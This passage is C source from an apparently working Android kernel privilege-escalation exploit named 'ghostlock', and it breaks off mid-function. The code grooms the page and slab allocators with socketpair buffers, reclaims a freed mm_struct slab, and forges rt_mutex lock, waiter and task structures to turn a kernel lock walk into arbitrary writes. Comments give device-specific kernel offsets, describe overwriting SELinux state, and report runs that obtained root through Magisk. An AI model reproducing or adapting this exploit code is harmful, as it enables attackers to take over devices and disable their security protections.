#include "common.h"
#include "runtime_struct_offsets.h"
#include "kernelsnitch/kernelsnitch.h"
#include "init_cred.h"

static struct kernelsnitch_shared_state *ks;
static size_t mm_objs_per_slab;
static unsigned char *skb_buf;
/* One socketpair is worth ~26 queued skbs on this device (wmem_max=262144, so
 * sk_sndbuf=524288, and each SKB_SEND_SIZE=0x4e80 skb charges ~0x5280 of
 * truesize).  Every queued skb holds exactly one order-2 frag, and the
 * (order 2, UNMOVABLE) per-CPU list is LIFO, so the *first* frag allocation
 * after close(memfd_leak) returns the discarded slab -- provided nothing else
 * allocates order-2 in between and the block really landed on that list.
 * Extra pairs are cheap insurance for the two failure modes that are not
 * LIFO-friendly: a block drained to the buddy (FIFO tail) and a block whose
 * pageblock migratetype is not UNMOVABLE (__rmqueue_fallback steals it back
 * once the UNMOVABLE pool is exhausted). */
/* ===========================================================================
 * PORT DEVIATION LEDGER
 * ---------------------------------------------------------------------------
 * This port is derived from upstream (YuKongA/ghostlock-app, support/util.cpp)
 * but has grown three mechanisms upstream does NOT have.  They were each added
 * to work around a symptom, and the symptom was often written down while the
 * *reason* was not -- which is how a working tree turns into folklore.  So:
 * every deviation gets an entry with WHAT / WHY / EVIDENCE / SWITCH / STATUS,
 * and it is to be updated whenever a run changes one of those fields.
 *
 * Upstream's prepare() tail, for reference (this is the baseline we deviate
 * from):
 *     sendmsg(pcp_shaping_sv[0]) -> pin_to_core -> close pre/post/spray memfds
 *     -> close(pcp_shaping_sv[0..1]) -> yield x4 -> close(leak_fd)
 *     -> SKB_RECLAIM_SENDS (=4) x sendmsg on ONE socketpair
 * Two frees (the shaping page, then the target slab) with NOTHING in between,
 * so the target lands on the PCP LIFO head and 4 frag allocations suffice.
 * Upstream: MM_ORDER=3 (32 KiB slab), SKB_SEND_SIZE=65536, 1 socketpair.
 * This port on dace: MM_SLAB_ORDER=2 (16 KiB slab), SKB_SEND_SIZE=20096,
 * SKB_RECLAIM_PAIRS=64 (default 48) x ~26 sends.
 *
 * --- D1. presteal_pool()  [GHOSTLOCK_PRESTEAL=1 default | =0 off]
 * WHAT  Hold ~1040 order-2 blocks across the mm_struct spray, then release the
 *       whole pool in one burst immediately before close(memfd_leak).
 * WHY   Two jobs, one buffer.  Held, it drains the MIGRATE_UNMOVABLE order-2
 *       pool so the spray's slab pages must come through __rmqueue_fallback(),
 *       which relabels the stolen pageblock UNMOVABLE -- without that the
 *       target's 4 discarded pages land on the *MOVABLE* pcp list and no
 *       UNMOVABLE skb frag can ever pop them.  Released, it drives pcp->count
 *       past `high` so the target's free_unref_page_commit() goes through
 *       free_pcppages_bulk() to the buddy, where the reclaim's own allocations
 *       can exhaust UNMOVABLE and force move_freepages_block().
 * WHY (upstream) Does not have it; upstream relies on pure LIFO ordering.
 * EVIDENCE 2026-10-01: PRESTEAL=0 still roots at BFU (3 walks won seq=1), so it
 *       is NOT load-bearing for correctness there; and PRESTEAL=0 does NOT fix
 *       AFU (first walk still panics).  D1 thus has no demonstrated necessity
 *       and no demonstrated harm -- an open question, not a fix.
 * STATUS KEEP as the default (BFU-proven), but treat as unproven.
 *
 * --- D2. flush_pcp_burst() pre-close  [GHOSTLOCK_FLUSH bit0=1 default]
 * WHAT  Close one prepare_ctx memfd per slab (one full->partial transition per
 *       slab) before close(memfd_leak).
 * WHY   __slab_free() sends each full->partial transition through
 *       put_cpu_partial(), and once the accumulated size passes s->cpu_partial
 *       __unfreeze_partials() hands the empty entries to discard_slab() and
 *       moves the rest to the node partial list -- which also raises
 *       n->nr_partial above min_partial, the precondition for a later
 *       last-object free to take the `slab_empty` path instead of leaving the
 *       target slab frozen-and-empty forever.
 * EVIDENCE 2026-10-01: FLUSH=0 panics at BFU, reproducibly (gl101 earlier;
 *       gl122 AND gl123 this round, with PRESTEAL=0).  So bit0 IS load-bearing.
 * STATUS KEEP, and do not "simplify" it away without re-running FLUSH=0.
 *
 * --- D3. flush_pcp_burst() post-close  [GHOSTLOCK_FLUSH bit1=2 default]
 * WHAT  The same poke again, after close(memfd_leak), on disjoint slabs.
 * WHY   Documented as the only thing that can recycle a target slab that was
 *       already frozen-and-empty at the last free.
 * EVIDENCE Every observed run prints post=0 -- it has never actually poked a
 *       slab.  So bit1 is inert in practice on this device; the reasoning for
 *       it is plausible but untested.
 * STATUS KEEP (harmless, off in effect) -- FLUSH=1 and FLUSH=3 are equivalent
 *       here, which is worth knowing before anyone reads meaning into the 3.
 *
 * Related, NOT a deviation but easy to forget:
 *  - `prepare_kernel_page ok` only checks that the byte of our *chosen* value
 *    landing on selinux_state.initialized is non-zero.  It does NOT verify that
 *    the reclaim actually got `base` back -- the payload page has no witness
 *    anywhere in the chain.  A miss therefore always ends in a panic.
 *  - W1 stores base+0x100, whose byte 2 lands on selinux_state.initialized;
 *    zero there silently strips SELinux labels from every inode created until
 *    the next boot (u:object_r:unlabeled:s0 on disk, survives reboot).  The
 *    guard in prepare_good_kernel_page() is keyed off the STAGE, not the route.
 * ===========================================================================
 */
static int reclaim_sv[SKB_RECLAIM_PAIRS][2];
static int reclaim_pairs;

/* GHOSTLOCK_BALLOON_MB / GHOSTLOCK_BALLOON_RELEASE -- see the balloon block in
 * prepare_kernel_page().  Kept file-scope so the release can happen at the one
 * moment that matters: immediately before the mm_struct slabs are allocated. */
static void *g_balloon;
static size_t g_balloon_sz;

static int reclaim_pair_count(void) {
  const char *s = getenv("GHOSTLOCK_PAIRS");
  if (s && *s) {
    int v = atoi(s);
    if (v > 0 && v <= SKB_RECLAIM_PAIRS) {
      return v;
    }
  }
  /* Default 48, not SKB_RECLAIM_PAIRS (64): presteal_pool(0) releases ~1040
   * order-2 blocks one instruction before the target free, so a reclaim of 416
   * frag pages (16 pairs) can only ever hit a target that already happens to be
   * the next block popped -- and that is a property of the *machine*, not of
   * the code: 1248 frag pages worked at AFU on the first attempt for W1, W2 and
   * W3, where 416 had failed five times running (2026-09-30).  48 pairs is
   * ~1248 frag pages == ~20 MB held, comfortably above the 1040 the burst
   * releases, so the sweep is exhaustive rather than lucky. */
  return 48;
}

static int reclaim_send_count(void) {
  const char *s = getenv("GHOSTLOCK_SENDS");
  if (s && *s) {
    int v = atoi(s);
    /* 0 is legal and means "do not reclaim at all": with nothing but the
     * single close(memfd_leak) inside the window, the nr_slab_unreclaimable
     * delta across it isolates whether that close really handed 4 pages back
     * to the order-2 pool, which every other measurement on this device is
     * too noisy to show. */
    if (v >= 0 && v <= 4096) {
      return v;
    }
  }
  return SKB_RECLAIM_SENDS;
}
/* The order-2 pool manoeuvre buffer.  Filled before the mm_struct spray and
 * held through it, then released in one burst just before close(memfd_leak).
 * Two jobs, one buffer, because both want the same alloc/keep/free ordering:
 *
 *  - Held, it drains the MIGRATE_UNMOVABLE order-2 pool.  Every slab page the
 *    mm_struct spray then asks for has to come through __rmqueue_fallback(),
 *    and for order < pageblock_order/2 that path only relabels the stolen
 *    pageblock once can_steal_fallback()'s counter has passed
 *    pageblock_order/2.  While it has not, the pages SLUB hands to mm_struct
 *    keep the pageblock's original MIGRATE_MOVABLE, which means the target
 *    slab's 4 pages, when finally discarded, land on the MOVABLE pcp list.
 *    No UNMOVABLE skb frag allocation ever pops that list -- which is exactly
 *    the failure observed: discard_slab ran (num_objs -16, nr_slabs -1) but
 *    the payload page never appeared at `base`.
 *
 *  - Released in one burst, it drives pcp->count past `high` so the very next
 *    free_unref_page_commit() commits through free_pcppages_bulk() to the
 *    buddy.  On the buddy free pages are still reachable: the reclaim's own
 *    allocations exhaust the UNMOVABLE order-2 list and the fallback then
 *    move_freepages_block()s the target's pageblock onto the UNMOVABLE list.
 *    A block parked on a mismatched pcp pindex is unreachable by any amount
 *    of extra allocation, which is why widening SKB_RECLAIM_PAIRS alone was
 *    never going to fix this.
 */
static int presteal_sv[SKB_PRESTEAL_PAIRS_MAX][2];
static int presteal_pairs;

/* How many socketpairs the order-2 pool manoeuvre may use.  Default 40
 * (~1040 blocks) drains free_area[Unmovable][2] and nothing else; larger values
 * keep going into the higher Unmovable orders, which is the lever that decides
 * whether a slab allocation is served directly (UNMOVABLE pageblock by
 * construction) or has to bet on __rmqueue_fallback() relabelling a stolen
 * pageblock.  See SKB_PRESTEAL_PAIRS_MAX in common.h. */
static int presteal_pair_limit(void) {
  const char *s = getenv("GHOSTLOCK_PRESTEAL_PAIRS");
  if (s && *s) {
    int v = atoi(s);
    if (v > 0 && v <= SKB_PRESTEAL_PAIRS_MAX) {
      return v;
    }
  }
  return SKB_PRESTEAL_PAIRS;
}

static int presteal_pool(int hold, struct iovec *iov) {
  int total = 0;
  if (hold) {
    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = iov;
    msg.msg_iovlen = 1;
    int sndbuf = 1 << 20;
    int pair_limit = presteal_pair_limit();
    for (int p = 0; p < pair_limit; p++) {
      presteal_sv[p][0] = -1;
      presteal_sv[p][1] = -1;
      if (socketpair(AF_UNIX, SOCK_STREAM, 0, presteal_sv[p]) < 0) {
        break;
      }
      setsockopt(presteal_sv[p][0], SOL_SOCKET, SO_SNDBUF, &sndbuf,
                 sizeof(sndbuf));
      int fl = fcntl(presteal_sv[p][0], F_GETFL, 0);
      if (fl >= 0) {
        fcntl(presteal_sv[p][0], F_SETFL, fl | O_NONBLOCK);
      }
      presteal_pairs++;
      for (int i = 0; i < 128; i++) { /* stops on EAGAIN, well before 128 */
        if (sendmsg(presteal_sv[p][0], &msg, MSG_DONTWAIT) <= 0) {
          break;
        }
        total++;
      }
    }
  } else {
    for (int p = 0; p < presteal_pairs; p++) {
      for (int i = 0; i < 2; i++) {
        if (presteal_sv[p][i] >= 0) {
          close(presteal_sv[p][i]);
          presteal_sv[p][i] = -1;
        }
      }
    }
    total = presteal_pairs;
    presteal_pairs = 0;
  }
  return total;
}

static struct mm_ctx prepare_ctx;static struct mm_ctx spray_ctx;
static struct mm_ctx pre_ctx;
static struct mm_ctx post_ctx;
static pid_t child_leak;

static long long ms_since(struct timespec *t0) {
  struct timespec now;
  clock_gettime(CLOCK_MONOTONIC, &now);
  return (now.tv_sec - t0->tv_sec) * 1000LL +
         (now.tv_nsec - t0->tv_nsec) / 1000000LL;
}

/* f2fs rollback drops everything since the last checkpoint, so fsync at
 * stage boundaries or a panicking run loses its own lines */
void log_sync(void) {
  fflush(stdout);
  fsync(STDOUT_FILENO);
}

/* ==================== crash-survivable logging ============================
 * The app mirrors this payload's stdout through jni_bridge into
 * $GHOSTLOCK_PAYLOAD_LOG with an fsync of at most 1/s, and logcat lives in RAM,
 * so a kernel panic takes the tail with it ("the log stops here" has twice been
 * mistaken for "it died here").  Every pr_* therefore ALSO comes here.
 *
 * NO HELD FD: the spray opens thousands of fds and some stage reuses/closes the
 * low range, so a held log fd put NUL-filled spray buffers into the log file
 * (measured 2026-10-04 22:31) and lost our own lines with them.  Open the path,
 * write, close.
 * ------------------------------------------------------------------------- */
int g_log_fd = -1;                 /* kept for ABI compat; unused */
static char g_log_path[512];

void gl_log_open_from_env(void) {
  const char *lp = getenv("GHOSTLOCK_PAYLOAD_LOG");
  if (lp && *lp && strlen(lp) < sizeof g_log_path)
    memcpy(g_log_path, lp, strlen(lp) + 1);
  else
    g_log_path[0] = 0;
}

static void gl_log_write(const char *buf, size_t n) {
  if (!n || !g_log_path[0]) return;
  int fd = open(g_log_path, O_WRONLY | O_CREAT | O_APPEND, 0666);
  if (fd < 0) return;
  ssize_t w = write(fd, buf, n);
  (void)w;
  close(fd);
}

void gl_log_mirror(const char *line) {
  if (!line || !g_log_path[0]) return;
  gl_log_write(line, strlen(line));
  gl_log_write("\n", 1);
}

void gl_crit(const char *fmt, ...) {
  char b[640];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(b, sizeof b, fmt, ap);
  va_end(ap);
  if (n <= 0) return;
  if (n > (int)sizeof b - 1) n = (int)sizeof b - 1;
  ssize_t w = write(STDOUT_FILENO, b, (size_t)n);
  (void)w;
  gl_log_write(b, (size_t)n);
}

/* Set when a walk is BUILT with init_task as an owner; promoted to *_walked by
 * the caller only after a walk really ran (see do_one_write). */
int g_init_task_pending;
int g_init_task_walked;

/* --------------------------------------------------------------------------
 * THE LOCK ADDRESS FOR GHOSTLOCK_LOCK_MM (see select_route_slot /
 * prepare_skb_payload).
 *
 * Two candidates, both read as a valid `struct rt_mutex_base` (wait_lock @0x00,
 * waiters.rb_node @0x08, waiters.rb_leftmost @0x10, owner @0x18):
 *
 *  - a leaked child mm_struct + 0x330.  BTF (device image) gives
 *      +0x330 core_state | +0x338 ioctx_lock | +0x340 ioctx_table | +0x348 owner
 *    so wait_lock = core_state = NULL when not dumping, rb_node = ioctx_lock = 0,
 *    rb_leftmost = ioctx_table, owner = mm->owner (a REAL task).  The catch is
 *    rb_leftmost: if that mm has an AIO context, ioctx_table != NULL and
 *    rt_mutex_has_waiters() is true, so rt_mutex_top_waiter() walks a tree that
 *    is not ours and hits BUG_ON(w->lock != lock) -- measured 2026-10-12
 *    (rt_mutex_adjust_prio_chain+0x1364, gl234 run 1, on walk#1).
 *
 *  - init_mm + 0x330 (GHOSTLOCK_LOCK_INITMM=1).  init_mm is a static mm_struct
 *    (mm/init-mm.c) that never has an AIO context, is never dumping, and leaves
 *    .owner NULL -- so EVERY field of the shape is structurally zero and
 *    rt_mutex_has_waiters() is false by construction.  No leak, no reclaim, no
 *    AIO caveat.  Address from the device's own kallsyms:
 *      init_mm = 0xffffffc00ac066d8, _text = 0xffffffc008000000  => +0x02C066D8
 *    (cross-checked in this tree against `T init_mm` in fw/nm.txt).
 *
 * NOTE: target.h's INIT_TASK_OFF (0x0211e280) does NOT match this kernel
 * (kallsyms says init_task is +0x02BC26C0), so do not derive from it.
 * ------------------------------------------------------------------------ */
#define DACE_INIT_MM_IMAGE (KIMAGE_TEXT_BASE + 0x02C066D8ULL)
#define LOCK_MM_DELTA 0x330UL

static uintptr_t lock_mm_addr(void) {
  /* ---- THE LEAKED mm IS THE DEFAULT AGAIN; init_mm IS OPT-IN --------------
   * The success condition at rt_mutex_top_waiter() is still
   *   *(lock + 0x10) == 0      [rb_leftmost]
   * but moving the lock to init_mm did NOT make that condition hold in
   * practice.  Measured 2026-10-12 18:1x (this keyboard, app route, lock
   * forced to init_mm + 0x330): the walk still died in
   * rt_mutex_adjust_prio_chain (+0x14ac), and the register dump shows
   *   x27 = ffffffc01b7fbb60
   * which is a VMALLOC/stack address -- NOT our init_mm lock (alias
   * ffffff8002c06a08).  So the engine followed a *different* lock pointer than
   * the one we staged, and changing WHERE our lock lives cannot fix that.
   *
   * What DID reach doors was the leaked-mm form: 2026-10-12 15:23 and 16:22
   * both opened a window and summoned Magisk with LOCK_MM=1 defaulting to
   * `last_mm_struct + 0x330`.  So that is the default again.
   *
   * init_mm + 0x330 is still available for A/B via GHOSTLOCK_LOCK_SRC=initmm.
   * It is a statically initialised mm_struct whose initialiser names none of
   * core_state/ioctx_lock/ioctx_table/owner, so *(lock+0x10) is zero by C
   * construction -- useful when the leaked mm happens to have AIO open, which
   * is what produced the +0x1364 variant at 17:26.
   */
  const char *src = getenv("GHOSTLOCK_LOCK_SRC");
  if (src && strcmp(src, "initmm") == 0)
    return data_addr(DACE_INIT_MM_IMAGE) + LOCK_MM_DELTA;
  if (last_mm_struct) return last_mm_struct + LOCK_MM_DELTA;
  return data_addr(DACE_INIT_MM_IMAGE) + LOCK_MM_DELTA;
}

uintptr_t page_base;
uintptr_t last_mm_struct;
uintptr_t fake_lock;
/* Second route tree (slot 1) inside the same page; see LOCK2_OFF. */
uintptr_t fake_lock2;
uintptr_t fake_w02;
uintptr_t fake_task2;
uintptr_t fake_w0;
uintptr_t fake_task;
uintptr_t fake_parent;
uintptr_t fake_right;
uintptr_t g_fake_right_override;
uintptr_t fake_dst;   /* rb_left of the forged node: the write destination */
uintptr_t fake_left;
uintptr_t fake_fops;

int pselect_custom_write;
uintptr_t pselect_custom_target;
int pselect_child_node;  /* Preserve initialized bytes when set. */

/* Point the route at slot 0 or slot 1 of the current page.  Slot 1 is what
 * makes the second write of a two-shot sequence (GHOSTLOCK_W2_SECOND) possible:
 * the first walk leaves slot 0's lock structurally unusable, so the second pass
 * needs its own lock/waiter/task triple. */
/* Owner tasks for slot 0 / slot 1.  Zero means "pick automatically". */
/* ------------------------------------------------------------------------
 * OWNER POOL.
 *
 * Measured rule (2026-09-30): ONE WALK PER OWNER TASK.  rt_mutex_adjust_prio_chain
 * boosts the lock owner, i.e. it inserts our forged waiter into the owner's
 * pi_waiters and leaves a link there that points at a waiter that no longer
 * exists; the next walk that reuses that owner dies at
 * rt_mutex_adjust_prio_chain+0xfa8 dereferencing it.
 *
 * That is also very likely why "attempt 2+ always panics": retry_write_stage
 * re-prepares a page but kept handing every attempt the same owner.  With a
 * pool of distinct real task_structs we can simply give each walk its own, and
 * then retrying inside one boot becomes legal -- which is the cheapest big
 * reliability win available (per-boot success goes from p to 1-(1-p)^N).
 *
 * prepare_skb_payload() takes the next two owners off the pool in rotation, so
 * slot 0 and slot 1 of every page are covered, and consecutive pages get fresh
 * ones.  Zero entries mean "no pool": fall back to the old behaviour.
 * ------------------------------------------------------------------------ */
uintptr_t g_owner_pool[8] = { 0 };
int g_owner_count = 0;
int g_walk_seq = 0;

uintptr_t g_route_owner[2] = { 0, 0 };
uintptr_t g_lock_mm_task[2] = { 0, 0 };

/* Which route slot the CURRENT route runs on.  select_route_slot() is the only
 * writer; the second (same-page) store in main.c restores it to 0 when it is
 * done, so every stage's FIRST route is slot 0 again.
 *
 * WHY THIS EXISTS (bug fixed 2026-10-15, run wq2): the mm-lock override in
 * prepare_skb_payload() used to force fake_lock AND fake_lock2 to the SAME
 * leaked mm+0x330 for every route.  The same-page second store then ran its
 * walk against the very lock the first walk had just consumed (rb_leftmost /
 * rb_node rewritten, entry erased), so rt_mutex_top_waiter() walked a tree that
 * was not ours and the kernel took
 *     kernel BUG at kernel/locking/rtmutex_common.h:118   (BUG_ON(w->lock != lock))
 * The code's own contract (main.c, "Slot 1: the first walk consumed slot 0's
 * lock ... so the second pass gets its own triple") was being violated by the
 * override, not honoured.  Slot 1 must keep the page's own LOCK2_OFF lock. */
int g_route_slot = 0;

void set_route_owners(uintptr_t slot0_owner, uintptr_t slot1_owner) {
  g_route_owner[0] = slot0_owner;
  g_route_owner[1] = slot1_owner;
  pr_info("route owners slot0=%016zx slot1=%016zx\n",
          (size_t)slot0_owner, (size_t)slot1_owner);
}

void select_route_slot(int slot) {
  if (!page_base) return;
  g_route_slot = slot;
  fake_lock = page_base + (slot ? LOCK2_OFF : LOCK_OFF);
  fake_w0   = page_base + (slot ? W02_OFF : W0_OFF);
  fake_task = page_base + (slot ? FAKE_TASK2_OFF : FAKE_TASK_OFF);
  /* EXPERIMENT (round153): point the forged waiter's `lock` at a KNOWN kernel
   * address that KernelSnitch already leaked, instead of the reclaimed page, to
   * test whether the PI walk can run against a lock we did NOT have to win from
   * the page allocator (that reclaim lottery is the whole ~20% wall).
   *
   * struct mm_struct + 0x330 reads as
   *   +0x330 core_state   -> wait_lock   (0 when not dumping)
   *   +0x338 ioctx_lock   -> waiters.rb_node  (0 when no AIO)
   *   +0x340 ioctx_table  -> waiters.rb_leftmost (0 when no AIO)
   *   +0x348 owner        -> owner = mm->owner, a REAL task_struct
   * i.e. an already-existing, known-address, self-consistent rt_mutex_base.
   * Requires the target process to use no AIO; off by default. */
  /* GHOSTLOCK_LOCK_ZERO: keep the page's own lock (a fresh, all-zero
   * rt_mutex_base per stage -- see config.h).  Measured 2026-10-14 (im1):
   * init_mm+0x330's empty tree + NULL owner let walk#1 complete cleanly
   * with the store landing; the leaked mm's real owner is what sends the
   * chain on into a garbage waiter (`waiter->lock == 0` at +0x1b0). */
  if (!GL_ON("GHOSTLOCK_LOCK_ZERO")) {
  const char *lm = getenv("GHOSTLOCK_LOCK_MM");
  if (lm && *lm) {
    uintptr_t lk = lock_mm_addr();
    /* SLOT 1 MUST KEEP THE PAGE'S OWN LOCK2_OFF LOCK.  One walk is destructive
     * (rt_mutex_dequeue/enqueue rewrite &lock->waiters.rb_node and rb_leftmost,
     * the erase consumes the entry), so handing the second pass the SAME lock
     * trips rt_mutex_top_waiter()'s BUG_ON(w->lock != lock) --
     * rtmutex_common.h:118, measured 2026-10-15 (wq2/wq3: walk#2 and walk#3 both
     * stamped fake_lock=<leaked mm>+0x330 and walk#3's consumer died).
     * Only the FIRST route of a stage borrows the mm lock; slot 1 keeps the
     * byte-identical duplicate triple the page already carries at
     * LOCK2_OFF / W02_OFF / FAKE_TASK2_OFF. */
    if (lk && slot == 0) fake_lock = lk;
    /* ... and the waiter's `task` must not be the page either (see the long
     * note in prepare_skb_payload): the walk's try_to_wake_up() would touch
     * fake_task->pi_lock, which lives in the payload page. */
    if (g_lock_mm_task[slot]) fake_task = g_lock_mm_task[slot];
    pr_warning("lock override: fake_lock=%016zx (= %s + 0x330)\n",
               (size_t)fake_lock,
               (getenv("GHOSTLOCK_LOCK_SRC") && strcmp(getenv("GHOSTLOCK_LOCK_SRC"), "initmm") == 0)
                   ? "init_mm(linear, rb_leftmost=0 by construction)" : "leaked mm");
  }
  } else {
    pr_warning("lock override: fake_lock=%016zx (= page + %s, zero tree/owner)\n",
               (size_t)fake_lock, slot ? "LOCK2_OFF" : "LOCK_OFF");
  }
  pr_info("route slot=%d lock=%016zx w0=%016zx task=%016zx\n", slot,
          (size_t)fake_lock, (size_t)fake_w0, (size_t)fake_task);
}

void set_pselect_write_mode(uintptr_t target, int mode) {
  pselect_custom_target = target;
  pselect_custom_write = mode;
}

void clear_pselect_write(void) {
  pselect_custom_write = 0;
  pselect_custom_target = 0;
}

int tcp_route_selected(void) {
  /* compact defaults to tcp; GHOSTLOCK_TCP_ROUTE=0 selects pselect */
  const char *s = getenv("GHOSTLOCK_TCP_ROUTE");
  if (s && *s && strcmp(s, "0") == 0) {
    return 0;
  }
  return active_offsets && active_offsets->compact_waiter;
}

/* The multicast-waiter carrier is the route the upstream dev branch uses for
 * 5.x.  A kernel whose offsets entry carries mcast_waiter_off opts into it by
 * default; GHOSTLOCK_ROUTE=tcp|pselect forces the legacy carriers and
 * GHOSTLOCK_MCAST=0 disables it. */
int multicast_route_selected(void) {
  const char *s = getenv("GHOSTLOCK_ROUTE");
  if (s && *s) {
    if (strcmp(s, "multicast") == 0) return 1;
    if (strcmp(s, "tcp") == 0 || strcmp(s, "pselect") == 0) return 0;
  }
  s = getenv("GHOSTLOCK_MCAST");
  if (s && *s && strcmp(s, "0") == 0) return 0;
  return active_offsets && active_offsets->mcast_waiter_off != 0;
}

/* Buffer index that overlays stale_waiter + 0.  env override first so the
 * geometry can be swept without a rebuild. */
unsigned multicast_waiter_off(void) {
  const char *s = getenv("GHOSTLOCK_MCAST_OFF");
  if (s && *s) {
    char *end = NULL;
    long v = strtol(s, &end, 0);
    if (end != s && !*end && v >= 0 && v <= 0x100) return (unsigned)v;
  }
  if (active_offsets && active_offsets->mcast_waiter_off)
    return active_offsets->mcast_waiter_off;
  return 0xB0;
}

unsigned g_mm_slab_order;
int g_diag;
/* ANSI colour switch shared by every pr_* macro (see kernelsnitch/utils.h).
 * 0 by default so a piped stdout can never carry an escape byte. */
int g_ansi_on;

/* ---------------------------------------------------------------------
 * Reclaim diagnostics.
 *
 * get_slabinfo() sums n->nr_slabs / n->total_objects over the node lists
 * only, so a slab that goes *frozen* onto the per-CPU partial list leaves
 * those counters exactly like a slab that was actually discarded.  Pairing
 * them with the node's nr_slab_unreclaimable page count separates the two:
 *
 *   num_objs -16, unrecl -4   -> discard_slab() ran, page went to the buddy
 *   num_objs -16, unrecl  0   -> only froze onto the per-CPU partial list
 *   num_objs   0, unrecl  0   -> still on the node partial list
 *
 * end_free_slab() decrements NR_SLAB_UNRECLAIMABLE_B by pages<<PAGE_SHIFT,
 * so an order-2 mm_struct slab is worth 4 pages here.  The counter is a
 * global node statistic with lazy per-CPU folding, so it is sampled several
 * times and the minimum is taken, and only in relative terms.
 * -------------------------------------------------------------------- */
#define DIAG_SAMPLES 5

/* mm_struct totals out of /proc/slabinfo.  strstr rather than a column
 * offset, so the proc indentation cannot silently break the read. */
static int diag_slab_line(unsigned long *num, unsigned long *slabs,
                          unsigned long *act, int *err) {
  *err = 0;
  FILE *f = fopen("/proc/slabinfo", "r");
  if (!f) {
    *err = errno;
    return 0;
  }
  char line[512];
  int found = 0;
  while (fgets(line, sizeof(line), f)) {
    if (line != strstr(line, "mm_struct ")) {
      continue;
    }
    char name[64];
    unsigned long a = 0, n = 0, sz = 0, per = 0, pages = 0, s0 = 0, s1 = 0;
    if (sscanf(line,
               "%63s %lu %lu %lu %lu %lu : tunables %*u %*u %*u "
               ": slabdata %lu %lu",
               name, &a, &n, &sz, &per, &pages, &s0, &s1) >= 6) {
      if (num) *num = n;
      if (slabs) *slabs = s0;
      if (act) *act = a;
      found = 1;
    }
    break;
  }
  fclose(f);
  return found;
}

/* nr_slab_unreclaimable in /proc/zoneinfo; node 0 per-node stats only, so
 * the first match.  Returns the hit count (0 means unreadable or renamed). */
static int diag_unreclaimable(unsigned long *out, int *err) {
  *err = 0;
  FILE *f = fopen("/proc/zoneinfo", "r");
  if (!f) {
    *err = errno;
    return 0;
  }
  char line[256];
  int seen = 0;
  unsigned long first = 0;
  while (fgets(line, sizeof(line), f)) {
    char *p = strstr(line, "nr_slab_unreclaimable");
    if (!p) {
      continue;
    }
    unsigned long x = 0;
    if (sscanf(p + 22, "%lu", &x) == 1) {
      if (!seen) {
        first = x;
      }
      seen++;
    }
  }
  fclose(f);
  if (out) {
    *out = first;
  }
  return seen;
}

/* ------------------------------------------------------------------------
 * LIGHT-WEIGHT mm_struct CACHE WITNESS (always on, two reads per prepare).
 *
 * diag_snap() above is the full instrument, but it needs GHOSTLOCK_DIAG=1 and
 * it samples /proc/zoneinfo five times in a row -- far too heavy to leave on
 * around a window that is supposed to contain nothing but close() and
 * sendmsg().  The mm_struct slab counters themselves are cheap and they are
 * the only external witness of the one thing that decides whether the walk
 * reads our payload or a stranger's memory:
 *
 *   slabs -1  -> discard_slab() really ran; the 4 target pages went back
 *   slabs  0  -> they never left, so `base` cannot be our payload no matter
 *                how many fragments the reclaim queues
 *
 * Comparing this against whether a stage landed separates "the block was
 * never freed" from "it was freed and somebody else got it" -- two different
 * bugs, and the AFU/BFU split is exactly the difference between them.
 * -------------------------------------------------------------------- */
static int mm_slab_probe(unsigned long *num, unsigned long *slabs,
                         unsigned long *act) {
  int err = 0;
  int ok = diag_slab_line(num, slabs, act, &err);
  if (!ok) {
    pr_warning("mm slab probe unreadable errno=%d\n", err);
  }
  return ok;
}

/* Free-running page-allocation counter plus the free-memory headlines.  The
 * delta of this counter over a short interval is the machine's allocation
 * churn, which is the quantity that separates a quiet (just-booted, BFU)
 * system from a busy one (AFU: apps live, low free memory, direct reclaim
 * already running) -- and churn in the free->reclaim window is what takes
 * the block away from us. */
static unsigned long long vmstat_alloc_pages(void) {
  FILE *f = fopen("/proc/vmstat", "r");
  if (!f) {
    return 0;
  }
  char key[64];
  unsigned long long val = 0, total = 0;
  while (fscanf(f, "%63s %llu", key, &val) == 2) {
    if (strcmp(key, "pgalloc_dma32") == 0 ||
        strcmp(key, "pgalloc_normal") == 0 ||
        strcmp(key, "pgalloc_movable") == 0) {
      total += val;
    }
  }
  fclose(f);
  return total;
}

static unsigned long meminfo_kb(const char *want) {
  FILE *f = fopen("/proc/meminfo", "r");
  if (!f) {
    return 0;
  }
  /* Line based: a token-by-token fscanf("%s %llu") desyncs on the trailing
   * "kB" token of every /proc/meminfo line (the next call then tries to read
   * "kB" as a number, returns 1, and the loop ends before the wanted key is
   * ever reached -- which is why this printed 0 kB for a while). */
  char line[256];
  unsigned long out = 0;
  while (fgets(line, sizeof(line), f)) {
    char key[64];
    unsigned long long val = 0;
    if (sscanf(line, "%63[^:]: %llu", key, &val) == 2 &&
        strcmp(key, want) == 0) {
      out = (unsigned long)val;
      break;
    }
  }
  fclose(f);
  return out;
}

static long long now_ms(void) {
  struct timespec t;
  clock_gettime(CLOCK_MONOTONIC, &t);
  return (long long)t.tv_sec * 1000 + t.tv_nsec / 1000000;
}

/* pages/second over `ms` milliseconds */
static long long churn_pages_per_sec(int ms) {
  unsigned long long a = vmstat_alloc_pages();
  long long t0 = now_ms();
  usleep((useconds_t)ms * 1000);
  unsigned long long b = vmstat_alloc_pages();
  long long dt = now_ms() - t0;
  if (dt <= 0) {
    dt = 1;
  }
  return (long long)(b - a) * 1000 / dt;
}

/* Wait for the allocator to be quiet before entering the critical window.
 * Disabled by default: it is only worth its latency while the system is
 * busy, and "busy" is exactly what the run has to measure first. */
/* Defined next to the settle gate further down; the churn line uses the same
 * metric cascade, so the prototypes have to come first. */
static long long settle_rate(int ms);
static const char *settle_metric_name(void);

static void churn_report_and_idle_gate(void) {
  /* Uses the same cascade as settle_gate(): reading /proc/vmstat directly here
   * is what made this line print "0 pages/s" inside the Wear app. */
  long long rate = settle_rate(120);
  pr_info("[churn] %lld %s memfree=%lu kB memavail=%lu kB\n", rate,
          settle_metric_name(), meminfo_kb("MemFree"),
          meminfo_kb("MemAvailable"));
  const char *e = getenv("GHOSTLOCK_IDLE");
  if (!(e && *e && strcmp(e, "0") != 0)) {
    return;
  }
  long long calm = 1500;
  const char *c = getenv("GHOSTLOCK_IDLE_CALM");
  if (c && *c) {
    calm = strtoll(c, NULL, 0);
  }
  long long max_wait = 3000;
  const char *w = getenv("GHOSTLOCK_IDLE_MAXMS");
  if (w && *w) {
    max_wait = strtoll(w, NULL, 0);
  }
  long long spent = 0;
  int probes = 0;
  while (rate > calm && spent < max_wait) {
    usleep(100000);
    spent += 100 + 100;
    probes++;
